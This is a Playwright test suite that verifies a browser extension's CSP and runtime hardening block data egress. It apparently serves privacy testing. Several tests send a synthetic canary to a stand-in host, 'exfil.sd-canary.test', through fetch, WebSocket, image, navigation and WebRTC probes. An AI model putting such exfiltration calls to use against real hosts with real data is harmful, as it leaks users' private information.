/**
 * G0a privacy gate (F27): real Chrome (Chrome for Testing 158), real unpacked extension, real
 * bundled firebase@13.4.0. Synthetic canaries only.
 *
 * Oracles: (1) ground-truth sink that ALL hostnames resolve to; (2) in-page CSP violation events.
 * Sensitivity: the CONTROL build (identical code, CSP removed) must leak to the sink — otherwise
 * a green privacy result would be meaningless.
 */
import { test, expect, chromium, type BrowserContext, type Page, type Worker } from '@playwright/test';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { startSink } from './sink.js';

const CANARY = 'SDCANARY-CHECKOUT-7f3a91';
const NORMATIVE_CSP = "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data: blob:; font-src 'self'; connect-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'; frame-src 'none'; frame-ancestors 'none'; worker-src 'self'; manifest-src 'none'; media-src 'none'; require-trusted-types-for 'script'; trusted-types 'none'";

/** Shape of the test-only probe page API (test-pages/sdk-probe.ts). */
type ProbeApi = {
  guarded: () => Promise<unknown>; raw: () => Promise<unknown>; probes: (base: string) => Promise<Record<string, string>>;
  navProbes: (base: string) => Promise<Record<string, string>>; webrtcProbe: (udpPort: number) => Promise<string>;
  realAvailability: () => Promise<string>; violations: { directive: string; blocked: string }[];
};
declare global { var __sdProbe: ProbeApi; }

type Env = { ctx: BrowserContext; sw: Worker; id: string; sink: Awaited<ReturnType<typeof startSink>>; dir: string };
const hostOf = (h: { sni: string | null; first: string; bytes: Buffer }): string =>
  h.sni ?? (/\r\nHost: ([^\r\n:]+)/i.exec(h.bytes.toString('latin1'))?.[1] ?? `raw:${h.first.slice(0, 40)}`);

// every hostname → sink. --allow-loopback-in-peer-connection: WebRTC skips the loopback interface by
// default, so STUN to the 127.0.0.1 sink would leave from a LAN address. Linux delivers that; Windows
// drops it (owner's Windows run, 28 Nov 2026: the CONTROL saw 0 UDP packets). With loopback allowed,
// the UDP oracle sees WebRTC egress on every OS, so the control and the test-build check stay comparable.
const baseArgs = (port: number) => [`--host-resolver-rules=MAP * 127.0.0.1:${port}`, '--no-proxy-server', '--allow-loopback-in-peer-connection'];

/**
 * Browser-operational baseline: hosts plain Chrome (no extension) contacts on its own in this
 * environment. Measured, not hand-written. Extension runs may not contact anything outside it.
 */
let BASELINE_HOSTS = new Set<string>();
test.beforeAll(async () => {
  const sink = await startSink();
  const dir = mkdtempSync(join(tmpdir(), 'sd-base-'));
  const ctx = await chromium.launchPersistentContext(dir, { channel: 'chromium', headless: true, args: baseArgs(sink.port) });
  const p = await ctx.newPage(); await p.goto('about:blank'); await p.waitForTimeout(6000);
  await ctx.close(); await sink.close(); rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  BASELINE_HOSTS = new Set(sink.hits.map(hostOf));
  console.log(`[baseline] browser-operational hosts (no extension): ${[...BASELINE_HOSTS].join(', ') || '(none)'}`);
});

async function launch(variant: 'test' | 'control'): Promise<Env> {
  const sink = await startSink();
  const ext = resolve('apps/extension/dist', variant);
  const dir = mkdtempSync(join(tmpdir(), 'sd-pw-'));
  const ctx = await chromium.launchPersistentContext(dir, {
    channel: 'chromium', headless: true,
    args: [`--disable-extensions-except=${ext}`, `--load-extension=${ext}`, ...baseArgs(sink.port)],
  });
  const sw = ctx.serviceWorkers()[0] ?? await ctx.waitForEvent('serviceworker', { timeout: 10_000 });
  const id = new URL(sw.url()).host;
  return { ctx, sw, id, sink, dir };
}
async function teardown(e: Env): Promise<void> { await e.ctx.close(); await e.sink.close(); rmSync(e.dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 }); }
async function openProbe(e: Env): Promise<Page> {
  const page = await e.ctx.newPage();
  await page.goto(`chrome-extension://${e.id}/test-pages/sdk-probe.html`);
  await page.waitForFunction(() => document.title === 'probe-ready');
  return page;
}
/** Leaks: plaintext canary, any probe/AI endpoint, or any host beyond the measured browser baseline. */
const FORBIDDEN_HOST = /(sd-canary\.test|firebasevertexai\.googleapis\.com|generativelanguage\.googleapis\.com|aiplatform\.googleapis\.com|firebaseinstallations|firebaseappcheck|recaptcha)/;
const RTC_CANARY = 'SDCANARYwebrtc7f3a91';
const udpCanary = (e: Env) => e.sink.udp.filter((u) => u.bytes.toString('latin1').includes(RTC_CANARY));
const canaryHits = (e: Env) => e.sink.hits
  .map((h) => ({ host: hostOf(h), canary: h.bytes.toString('latin1').includes(CANARY) }))
  .filter((h) => h.canary || FORBIDDEN_HOST.test(h.host) || !BASELINE_HOSTS.has(h.host));

test.describe('manifest', () => {
  test('test build carries the exact normative CSP; control build has none', () => {
    const m = JSON.parse(readFileSync('apps/extension/dist/test/manifest.json', 'utf8'));
    expect(m.content_security_policy.extension_pages).toBe(NORMATIVE_CSP);
    expect(m.web_accessible_resources).toBeUndefined();
    expect(m.externally_connectable).toEqual({ ids: [] });
    expect(m.permissions.sort()).toEqual(['activeTab', 'scripting', 'sidePanel']);
    expect(m.host_permissions).toBeUndefined();
    const c = JSON.parse(readFileSync('apps/extension/dist/control/manifest.json', 'utf8'));
    expect(c.content_security_policy).toBeUndefined();
  });
});

test.describe('CONTROL build (no CSP) — proves the harness detects egress', () => {
  test('deliberate probes and the raw SDK cloud fallthrough reach the sink', async () => {
    const e = await launch('control');
    try {
      const page = await openProbe(e);
      const base = `http://exfil.sd-canary.test`;
      await page.evaluate((b) => globalThis.__sdProbe.probes(b), base);
      const raw = await page.evaluate(() => globalThis.__sdProbe.raw());
      await page.waitForTimeout(1000);
      const nav = await page.evaluate((b) => globalThis.__sdProbe.navProbes(b), base);
      const rtc = await page.evaluate((port) => globalThis.__sdProbe.webrtcProbe(port), e.sink.port);
      const paths = e.sink.hits.map((h) => h.first);
      // Every CSP-governed channel (review M3) and every non-CSP channel (review H1) must be observable.
      for (const ch of ['fetch', 'beacon', 'ws', 'img', 'css', 'font', 'iframe', 'prefetch', 'sse', 'winopen', 'tabscreate', 'anchor'])
        expect(paths.some((p) => p.includes(`/${ch}?c=${CANARY}`)), `control ${ch}: ${JSON.stringify(nav)}`).toBe(true);
      expect(rtc).toBe('attempted');
      console.log(`[observation] control WebRTC STUN sources: ${[...new Set(udpCanary(e).map((u) => u.from.split(':')[0]))].join(', ') || '(none)'}`);
      expect(udpCanary(e).length, 'control WebRTC STUN carrying canary reaches UDP sink').toBeGreaterThan(0);
      // The exact oracle used for the test build must report leaks here (review H3).
      expect(canaryHits(e).length).toBeGreaterThan(0);
      // The SDK, with LanguageModel hidden and ONLY_ON_DEVICE, opens TLS to the Firebase AI endpoint.
      expect(e.sink.hits.some((h) => h.sni === 'firebasevertexai.googleapis.com'), `raw SDK result ${JSON.stringify(raw)}`).toBe(true);
      // SW egress is observable too.
      await e.sw.evaluate(async (b) => { try { await fetch(`${b}/sw-fetch?c=SDCANARY-CHECKOUT-7f3a91`); } catch { /* */ } }, base);
      await page.waitForTimeout(500);
      expect(e.sink.hits.some((h) => h.first.includes('/sw-fetch?c='))).toBe(true);
    } finally { await teardown(e); }
  });
});

test.describe('TEST build (normative CSP) — fail-closed private zone (extension pages + service worker)', () => {
  test('guarded adapter refuses before the SDK when LanguageModel is missing; zero sink hits', async () => {
    const e = await launch('test');
    try {
      const page = await openProbe(e);
      const r = await page.evaluate(() => globalThis.__sdProbe.guarded());
      expect(r).toMatchObject({ ok: false, reason: 'capability_missing', source: 'unavailable' });
      await page.waitForTimeout(1000);
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });

  test('raw SDK fallthrough is attempted but blocked by CSP (defence in depth); zero sink hits', async () => {
    const e = await launch('test');
    try {
      const page = await openProbe(e);
      const r = await page.evaluate(() => globalThis.__sdProbe.raw()) as { ok: boolean };
      expect(r.ok).toBe(false);
      const v = await page.evaluate(() => globalThis.__sdProbe.violations as { directive: string; blocked: string }[]);
      expect(v.some((x) => x.directive === 'connect-src' && x.blocked.includes('firebasevertexai.googleapis.com'))).toBe(true);
      await page.waitForTimeout(1000);
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });

  test('all nine CSP-governed egress channels from an extension page are blocked; zero sink hits', async () => {
    const e = await launch('test');
    try {
      const page = await openProbe(e);
      await page.evaluate((b) => globalThis.__sdProbe.probes(b), 'http://exfil.sd-canary.test');
      const v = await page.evaluate(() => globalThis.__sdProbe.violations as { directive: string }[]);
      const directives = new Set(v.map((x) => x.directive));
      for (const d of ['connect-src', 'img-src', 'style-src-elem', 'frame-src']) expect(directives.has(d), `violation for ${d}: ${[...directives].join(',')}`).toBe(true);
      // Baseline-host blind spot (review M1): the sink cannot attribute TLS to accounts.google.com, so
      // the CSP oracle must show that request was blocked.
      const vAll = await page.evaluate(() => globalThis.__sdProbe.violations);
      expect(vAll.some((x) => x.directive === 'connect-src' && x.blocked.includes('accounts.google.com'))).toBe(true);
      await page.waitForTimeout(1000);
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });

  test('service worker egress is blocked by the same CSP; zero sink hits', async () => {
    const e = await launch('test');
    try {
      const res = await e.sw.evaluate(async (b) => {
        const out: string[] = [];
        try { await fetch(`${b}/sw-fetch?c=SDCANARY-CHECKOUT-7f3a91`); out.push('fetch:resolved'); } catch { out.push('fetch:rejected'); }
        try { await fetch(`${b}/sw-nocors`, { mode: 'no-cors' }); out.push('nocors:resolved'); } catch { out.push('nocors:rejected'); }
        try { new WebSocket(b.replace('http', 'ws') + '/sw-ws'); out.push('ws:constructed'); } catch { out.push('ws:threw'); }
        await new Promise((r) => setTimeout(r, 1000));
        return out;
      }, 'http://exfil.sd-canary.test');
      expect(res).toContain('fetch:rejected');
      expect(res).toContain('nocors:rejected');
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });

  test('records the real LanguageModel availability in this browser (observation, not a pass criterion)', async () => {
    const e = await launch('test');
    try {
      const page = await openProbe(e);
      const a = await page.evaluate(() => globalThis.__sdProbe.realAvailability());
      test.info().annotations.push({ type: 'observed-availability', description: String(a) });
      console.log(`[observation] LanguageModel.availability(text-only) in this Chromium: ${a}`);
      expect(typeof a).toBe('string');
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });
});

test.describe('TEST build — channels the CSP does not govern (navigation, WebRTC)', () => {
  test('window.open, chrome.tabs.create, anchor clicks and WebRTC are disabled by runtime hardening; zero TCP/UDP hits', async () => {
    const e = await launch('test');
    try {
      const page = await openProbe(e);
      const nav = await page.evaluate((b) => globalThis.__sdProbe.navProbes(b), 'http://exfil.sd-canary.test');
      expect(nav.winopen).toMatch(/^threw:SecurityError/);
      expect(nav.tabscreate).toMatch(/^rejected:SecurityError/);
      const rtc = await page.evaluate((port) => globalThis.__sdProbe.webrtcProbe(port), e.sink.port);
      expect(rtc).toMatch(/^threw:SecurityError/); // refusing constructor (counted by the F39 meter), no peer connection is created
      await page.waitForTimeout(1500);
      expect(canaryHits(e)).toEqual([]);
      expect(udpCanary(e)).toEqual([]);
      expect(e.ctx.pages().map((p) => p.url()).filter((u) => u.includes('sd-canary'))).toEqual([]);
    } finally { await teardown(e); }
  });
});

test.describe('panel under the strict CSP', () => {
  test('renders with zero console errors (Chrome logs CSP violations as console errors) and zero leaks; reports rules-only when unavailable', async () => {
    const e = await launch('test');
    try {
      const page = await e.ctx.newPage();
      const errors: string[] = [];
      page.on('console', (m) => { if (m.type() === 'error') errors.push(m.text()); });
      page.on('pageerror', (err) => errors.push(err.message));
      await page.goto(`chrome-extension://${e.id}/panel.html`);
      await expect(page.getByRole('heading', { name: 'Square Deal' })).toBeVisible();
      // Observed availability in this container is 'unavailable' (no GPU); the copy must say rules only.
      await expect(page.getByText(/rules only/)).toBeVisible();
      await expect(page.getByText(/0 AI checks ran on this device/)).toBeVisible();
      await page.waitForTimeout(1000);
      expect(errors).toEqual([]);
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });
});

test.describe('owner real-Nano harness page (test build)', () => {
  test('loads under the production CSP with zero errors and reports the observed capability', async () => {
    const e = await launch('test');
    try {
      const page = await e.ctx.newPage();
      const errors: string[] = [];
      page.on('console', (m) => { if (m.type() === 'error') errors.push(m.text()); });
      page.on('pageerror', (err) => errors.push(err.message));
      await page.goto(`chrome-extension://${e.id}/test-pages/nano-harness.html`);
      await expect(page.getByText(/^Capability: /)).toBeVisible();
      const cap = await page.getByText(/^Capability: /).textContent();
      console.log(`[observation] harness capability in this Chromium: ${cap}`);
      await page.waitForTimeout(500);
      expect(errors).toEqual([]);
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });
});

test.describe('F39 privacy meter records CSP-blocked attempts (test build)', () => {
  test('egress probes from the panel page are blocked, counted by the meter (≥ 1), and the log holds no URL; zero sink hits', async () => {
    const e = await launch('test');
    try {
      const page = await e.ctx.newPage();
      await page.goto(`chrome-extension://${e.id}/panel.html`);
      await expect(page.getByRole('heading', { name: 'Square Deal' })).toBeVisible();
      await expect(page.getByText('0 blocked network attempts')).toBeVisible();
      await expect(page.getByText('0 answers thrown away because they didn’t come from this device')).toBeVisible();
      // Egress probes from the panel document itself (CSP connect-src / img-src 'none' for foreign hosts).
      const r = await page.evaluate(async (b) => {
        const out: string[] = [];
        try { await fetch(`${b}/panel-fetch?c=SDCANARY-CHECKOUT-7f3a91`); out.push('fetch:resolved'); } catch { out.push('fetch:rejected'); }
        const img = new Image(); img.src = `${b}/panel-img?c=SDCANARY-CHECKOUT-7f3a91`; out.push('img:set');
        await new Promise((res) => setTimeout(res, 500));
        return out;
      }, 'http://exfil.sd-canary.test');
      expect(r).toContain('fetch:rejected');
      const meter = page.getByText(/^\d+ blocked network attempts?$/);
      await expect(meter).not.toHaveText('0 blocked network attempts');
      const count = async (): Promise<number> => Number(/^(\d+)/.exec((await meter.textContent()) ?? '')?.[1] ?? '0');
      const n = await count();
      console.log(`[observation] panel meter after real fetch/img probes: ${n} blocked network attempt(s)`);
      expect(n).toBeGreaterThanOrEqual(1);
      // A refusal by boot.ts hardening (not governed by the CSP) is counted too: exactly one more.
      const w = await page.evaluate((b) => { try { window.open(`${b}/panel-open?c=SDCANARY-CHECKOUT-7f3a91`); return 'opened'; } catch (err) { return `threw:${(err as Error).name}`; } }, 'http://exfil.sd-canary.test');
      expect(w).toBe('threw:SecurityError');
      await expect.poll(count).toBe(n + 1);
      // Kinds are not merged: nothing here is a discarded model result.
      await expect(page.getByText('0 answers thrown away because they didn’t come from this device')).toBeVisible();
      // The rendered panel never shows the blocked URL or canary.
      const body = await page.locator('body').innerText();
      expect(body).not.toContain('sd-canary');
      expect(body).not.toContain('SDCANARY');
      await page.waitForTimeout(1000);
      expect(canaryHits(e)).toEqual([]);
    } finally { await teardown(e); }
  });
});

